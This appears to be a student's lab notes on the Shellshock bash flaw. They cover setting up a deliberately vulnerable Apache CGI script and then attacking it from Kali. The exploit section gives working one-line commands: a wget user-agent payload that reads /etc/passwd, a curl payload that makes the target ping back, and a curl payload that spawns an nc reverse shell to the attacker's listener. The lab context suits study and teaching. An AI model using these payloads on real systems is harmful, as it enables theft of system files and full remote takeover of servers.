# Shellshock
## Testing vulnerability
Creating a variable that holds a function as its string:
* `[function_name]='() { echo '[any string]';}'`
* `echo [function_name]`

Should return `() { [input string];}`

Pass the function to a child shell:
* `export [function_name]`
* `bash`
* within bash: `[function_name]`
* Should return `[input string]` (the result of the echo command in the function held in the variable string)

## Set up Apache CGI
Edit the apache2 config file: `sudo nano /etc/apache2/apache2.conf` and append the following to the end of the file:

    ScriptAlias /cgi-bin/ /usr/lib/cgi-bin/
    <Directory "/usr/lib/cgi-bin">
    Options +ExecCGI
    AddHandler cgi-script .cgi
    Options FollowSymLinks
    </Directory>

Create [filename].cgi file in /usr/lib/cgi-bin (sudo) with the following:

    #!/bin/bash
    echo "Content-type: text/plain"
    echo 
    echo "The Time is:"
    date

* Change permissions of the new .cgi file: `sudo chmod 755 [filename].cgi`
* Restart apache: `systemctl restart apache`
* Connect to the web server in a browser at [ip address]/cgi-bin/[filename].cgi
* On a Kali system: test curl on the vulnerable system: `curl -v http://[vulnerable IP]/cgii-bin/[filename].cgi

## WGET /etc/passwd Exploit
* `wget -U "() { test;};echo \"Content-type: text/plain\"; echo; echo; /bin/cat /etc/passwd" http://[vulnerable IP]/cgi-bin/sec335.cgi
    * This downloads a copy of the vulnerable server's /etc/passwd file and saves it to the local machine.

## Remote Shell with Curl and Netcat
Quick Test with Ping:
* Use curl to make the target ping back to the Kali system: `curl -v -A "() { test;}; /bin/ping [IP address -c3" [URL]`

Reverse Shell:
* Listen on Kali: `nc -lnvp 4444`
* Use curl to make the vulnerable target connect: `curl -v -A "() { test;}; nc [Kali IP] 4444 -e /bin/bash" [URL]`
* **SUCCESS** (?)